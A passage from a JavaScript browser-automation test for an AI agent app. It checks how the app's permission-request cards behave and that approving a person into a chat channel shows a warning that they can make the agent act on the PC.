    check('an updated change takes the old one\'s place, and its Allow waits for a new look', () => assert.deepEqual(updated, [1, true, false, true]));
    // the same with the same ids: the new question still gets buttons of its own
    await js(`(() => { window.slept = false; window.old = document.querySelector('${V2}'); return 0; })()`); change('@2', '+third');
    await until('the third text', `/\\+third/.test(document.querySelector('[data-testid="message-acp-permission-card"]').innerText)`); await until('it to wake', `window.slept && !document.querySelector('[data-aiondx-soon]')`);
    const renewed = await js(`window.old !== document.querySelector('${V2}')`);
    check('one sent again with the same choices waits for a new look too', () => assert.equal(renewed, true));
    refuse = true; const at2 = await js(`(() => { const r = document.querySelector('${V2}').getBoundingClientRect(); return [r.left + r.width / 2, r.top + r.height / 2]; })()`);
    await click(at2); await until('the refusal', `!!document.querySelector('[data-testid="message-acp-permission-error"]')`);
    const kept = await js(`(() => { const b = document.querySelector('${V2}'); return !!b && !b.disabled && !b.closest('fieldset').disabled; })()`);
    refuse = false; await click(at2); for (let i = 0; i < 60 && answered.length < 2; i++) await sleep(50);
    check('an answer the core refuses leaves the card open, and the choice goes out as it came', () => assert.deepEqual([kept, answered.map((a) => a[1].data)], [true, ['allow@2', 'allow@2']]));
    answered = [];
    // answering still works
    waiting = [restored('press', QUESTIONS.command)];
    await load(); await drawn('back');
    await js(`document.querySelector('[data-testid="message-permission-option-allow"]').click()`);
    for (let i = 0; i < 60 && !answered.length; i++) await sleep(50);
    check('its buttons answer the question', () => { assert.equal(answered.length, 1); assert.match(answered[0][0], /r-press/); });
    // the page where a person is let into a chat channel says what that means, beside the button
    channel = true;
    await go('about:blank'); await sleep(50); await go(url + '/#/settings/webui');
    // the app has a tab for it, a browser only this page; the channel's own part may have to be opened
    await until('the person', `(() => { const see = document.body.innerText.includes('Somebody'); if (!see) { document.querySelector('[data-webui-tab="channels"]')?.click();
      const name = [...document.querySelectorAll('span, div, h3')].filter((e) => !e.children.length && e.textContent.trim() === 'Telegram' && e.closest('[class*="cursor-pointer"], .arco-collapse-item-header')).pop(); if (name && !name.dataset.pressed) { name.dataset.pressed = 1; name.click(); } } return see; })()`);
    const beside = await js(`(() => { const n = [...document.querySelectorAll('[data-testid="aiondx-channel-approve-note"]')], row = n[0]?.closest('.justify-between'); if (row) row.scrollIntoView({ block: 'center' }); const r = n[0]?.getBoundingClientRect(); return { count: n.length, text: n[0]?.innerText, row: row?.innerText ?? '', seen: !!r && r.width > 100 && r.height > 0 }; })()`);
    check('letting a person into a chat channel says what they can do, beside the button', () => { assert.equal(beside.count, 1); assert.match(beside.text, /can make the agent act on this PC\. You won't be asked/); assert.match(beside.row, /Somebody[^]*Approve[^]*Reject/); assert.ok(beside.seen); });
    if (process.argv.includes('--shots')) fs.writeFileSync(path.join(process.argv[process.argv.indexOf('--shots') + 1], 'channel.png'), Buffer.from((await cmd('Page.captureScreenshot', {})).data, 'base64'));
    }
    check('the page raised no error of its own', () => assert.deepEqual(faults.filter((f) => /aionDxAbout|raw_input/.test(f)), []));
    check('a piece the core can\'t pass on is named', () => { const t = about({ input: { command: 'x' }, shown: [], content: [{ type: 'not_shown', kind: 'terminal' }, { type: 'not_shown', kind: 'image' }, { type: 'not_shown', kind: 'other' }] }).dxMore[0][1]; assert.deepEqual(t.split('\n\n').map((l) => l.replace(/\. The agent sent it with this question\.$/, '')), ['Not shown here: what a terminal of the agent says', 'Not shown here: a picture', 'Not shown here: something this card can\'t show']); });
    check('a cyclic input says that it cannot be shown', () => { const a = {}; a.a = a; assert.deepEqual(about({ input: a, shown: [] }).detail, 'These details can\'t be shown.'); });
  } catch (e) { failed++; console.log('FAIL  ' + (e.stack || e)); }
  finally {
    await Promise.race([send('Browser.close').catch(() => {}), sleep(2000)]);
    if (edge.exitCode === null) await new Promise((r) => { edge.once('exit', r); setTimeout(() => { edge.kill(); r(); }, 4000); });
    server.closeAllConnections(); server.close();
    await sleep(500);
    try { fs.rmSync(profile, { recursive: true, force: true, maxRetries: 20, retryDelay: 250 }); } catch { /* temp */ }
    console.log(`\n${passed}/${passed + failed} passed`);
    process.exit(failed ? 1 : 0);
  }
})();
